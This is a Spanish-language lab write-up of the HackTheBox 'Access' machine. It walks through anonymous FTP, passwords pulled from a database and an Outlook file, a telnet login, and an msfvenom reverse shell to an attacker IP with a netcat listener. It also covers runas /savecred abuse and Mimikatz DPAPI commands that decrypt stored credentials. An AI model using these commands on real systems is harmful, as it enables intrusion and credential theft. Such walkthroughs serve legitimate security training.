---
hidden: true
icon: windows
---

# Access HackTheBox Writeup

{% embed url="https://app.hackthebox.com/machines/Access" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## &#x20;Reconnaissance

creacion espacio de trabajo

{% code overflow="wrap" %}
```bash
mkdir Access
cd !$

mkt 

ping -c 1 10.129.6.20
settarget Access 10.129.6.20
```
{% endcode %}

vemos que es una maquina windows

<figure><img src="../../../.gitbook/assets/image (1485).png" alt=""><figcaption></figcaption></figure>

scan nmap&#x20;

{% code overflow="wrap" %}
```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.6.20 -oG allPorts
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1486).png" alt=""><figcaption></figcaption></figure>

ports scan versioning 21,23,80

{% code overflow="wrap" %}
```bash
nmap -sCV -p21,23,80 10.129.6.20 -oN targeted
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1487).png" alt=""><figcaption></figcaption></figure>

vemos que ftp anonymosu esta abierto

{% code overflow="wrap" %}
```bash
ftp anonymous@10.129.6.20
```
{% endcode %}

y vemos dos carpetas backups y engineer

<figure><img src="../../../.gitbook/assets/image (1488).png" alt=""><figcaption></figcaption></figure>

en backups hay un archivo back.mdb y en enginer un access control .zip (en modo binary el backup.mdb))

<figure><img src="../../../.gitbook/assets/image (1489).png" alt=""><figcaption></figcaption></figure>

si hacemos este comando podemos ver todas las tablss de mdb&#x20;

{% code overflow="wrap" %}
```bash
mdb-tables backup.mdb
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1490).png" alt=""><figcaption></figcaption></figure>

vamos a crear los csv para cada tabla con el contenido&#x20;

{% code overflow="wrap" %}
```bash
for table in $(mdb-tables backup.mdb); do
    mdb-export backup.mdb "$table" > "$table.csv"
done
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1491).png" alt=""><figcaption></figcaption></figure>

y vemos que hay un archivo auth\_user.csv con el contenido siguiente

{% code overflow="wrap" %}
```bash
id,username,password,Status,last_login,RoleID,Remark
25,"admin","admin",1,"08/23/18 21:11:47",26,
27,"engineer","access4u@security",1,"08/23/18 21:13:36",26,
28,"backup_admin","admin",1,"08/23/18 21:14:02",26,
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1492).png" alt=""><figcaption></figcaption></figure>

y descompimimosel zip con la contraseña de engineer

{% code overflow="wrap" %}
```bash
7z x Access\ Control.zip

access4u@security
```
{% endcode %}

y es un archivo&#x20;

> Access Control.pst: Microsoft Outlook Personal Storage (>=2003, Unicode, version 23), dwReserved1=0x234, dwReserved2=0x22f3a, bidUnused=0000000000000000, dwUnique=0x39, 271360 bytes, bCryptMethod=1, CRC32 0x744a1e2e

<figure><img src="../../../.gitbook/assets/image (1493).png" alt=""><figcaption></figcaption></figure>

vamos ahora a decryptar el pst&#x20;

{% code overflow="wrap" %}
```bash
readpst -cv -e -o output Access\ Control.pst
```
{% endcode %}

se genera un aarchivo eml&#x20;

<figure><img src="../../../.gitbook/assets/image (1494).png" alt="" width="563"><figcaption></figcaption></figure>

con este contenido&#x20;

{% code overflow="wrap" %}
```bash
Hi there,

The password for the “security” account has been changed to 4Cc3ssC0ntr0ller.  Please ensure this is passed on to your engineers.

Regards,

John
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1495).png" alt=""><figcaption></figcaption></figure>

* tenemos las contraseña 4Cc3ssC0ntr0ller para la cuenta security nos conectamos&#x20;

{% code overflow="wrap" %}
```bash
telnet 10.129.6.20 23
```
{% endcode %}

* security
* 4Cc3ssC0ntr0ller

<figure><img src="../../../.gitbook/assets/image (1496).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

<figure><img src="../../../.gitbook/assets/image (1497).png" alt="" width="563"><figcaption></figcaption></figure>

### Privilege escalation Stored Credentials (Runas)

vemos podemos listar la contraseña de admin&#x20;

{% code overflow="wrap" %}
```bash
cmdkey /list
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1500).png" alt=""><figcaption></figcaption></figure>

entonces para explotarlo vamos a crear una shell

{% code overflow="wrap" %}
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.15.2 LPORT=1234 -f exe > nikos.exe
```
{% endcode %}

y nos la pasamos a la maquina victima&#x20;

nos ponemos en escucha por el puerto 1234

{% code overflow="wrap" %}
```bash
nc -nlvp 1234
```
{% endcode %}

y lanzamos esto&#x20;

{% code overflow="wrap" %}
```bash
runas /savecred /user:ACCESS\Administrator "nikos.exe"
```
{% endcode %}

y somos amdin

<figure><img src="../../../.gitbook/assets/image (1501).png" alt=""><figcaption></figcaption></figure>

flag root

<figure><img src="../../../.gitbook/assets/image (1502).png" alt=""><figcaption></figcaption></figure>

ahora dumpeamos con mimikats la contraseña

### Localizar los blobs de credenciales

Los blobs están en el perfil del usuario `security` (que es quien ejecutó `runas /savecred` originalmente). Hay que usar `/a` porque son archivos ocultos.

cmd

{% code overflow="wrap" %}
```bash
dir /a C:\Users\security\AppData\Roaming\Microsoft\Credentials
```
{% endcode %}

* 0F16D9D2A97B325E559235F507B7AB01
* 538 51AB168BE4BDB3A603DADE4F8CA81290

<figure><img src="../../../.gitbook/assets/image (1503).png" alt=""><figcaption></figcaption></figure>

El blob correcto es **`51AB168BE4BDB3A603DADE4F8CA81290`** porque su fecha (`08/22/2018`) coincide con la del archivo `.lnk` del escritorio público. El otro (`0F16D9D2...`) fue creado durante tus propias interacciones

### : Obtener el GUID de la master key

Mimikatz lee el blob y nos dice qué master key se necesita para descifrarlo.

{% code overflow="wrap" %}
```bash
mimikatz.exe "dpapi::cred /in:C:\Users\security\AppData\Roaming\Microsoft\Credentials\51AB168BE4BDB3A603DADE4F8CA81290" "exit"
```
{% endcode %}

recuperamos el uid&#x20;

* guidMasterKey: 0792c32e-48a5-4fe3-8b43-d93d64590580

<figure><img src="../../../.gitbook/assets/image (1504).png" alt=""><figcaption></figcaption></figure>

### Buscar la master key en memoria

Ejecutamos un volcado de las master keys DPAPI cargadas en LSASS.

{% code overflow="wrap" %}
```bash
mimikatz.exe "privilege::debug" "sekurlsa::dpapi" "exit"
```
{% endcode %}

**Problema encontrado:** En el volcado **no aparece** el GUID `{0792c32e-...}`. Esto ocurre porque:

* La master key pertenece al perfil de **`security`**.
* Ahora mismo estamos ejecutando como **`Administrator`**, en otra sesión.
* La master key de `security` **no está cargada en memoria** en este contexto.

En el volcado solo vimos master keys de `Administrator` y `ACCESS$`:

```
GUID : {9851d4a5-f9b1-4277-b4ee-188e11f8e997}   → Administrator
GUID : {43ea2159-28dc-4507-90bd-751f19e7db5d}   → ACCESS$
```

### Paso 4: Descifrar la master key desde disco (solución)

Como la master key no está en memoria, la desciframos **directamente del archivo en disco** usando la contraseña del usuario `security` (`4Cc3ssC0ntr0ller`), que ya conocemos.

Primero localizamos el archivo de la master key:

{% code overflow="wrap" %}
```bash
dir /a C:\Users\security\AppData\Roaming\Microsoft\Protect\S-1-5-21-953262931-566350628-63446256-1001
```
{% endcode %}

📌 El SID termina en **`-1001`** (usuario `security`), no en `-500` (Administrator).

Luego desciframos la master key con Mimikatz:

{% code overflow="wrap" %}
```bash
mimikatz.exe "dpapi::masterkey /in:C:\Users\security\AppData\Roaming\Microsoft\Protect\S-1-5-21-953262931-566350628-63446256-1001\0792c32e-48a5-4fe3-8b43-d93d64590580 /sid:S-1-5-21-953262931-566350628-63446256-1001 /password:4Cc3ssC0ntr0ller" "exit"
```
{% endcode %}

&#x20;**El SHA1 de la master key es:** `bf6d0654ef999c3ad5b09692944da3c0d0b68afe`

<figure><img src="../../../.gitbook/assets/image (1506).png" alt=""><figcaption></figcaption></figure>

### Descifrar el blob de credencial

Con el SHA1 de la master key ya podemos descifrar el blob y obtener la contraseña

{% code overflow="wrap" %}
```bash
mimikatz.exe "dpapi::cred /in:C:\Users\security\AppData\Roaming\Microsoft\Credentials\51AB168BE4BDB3A603DADE4F8CA81290 /masterkey:bf6d0654ef999c3ad5b09692944da3c0d0b68afe" "exit"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1505).png" alt=""><figcaption></figcaption></figure>
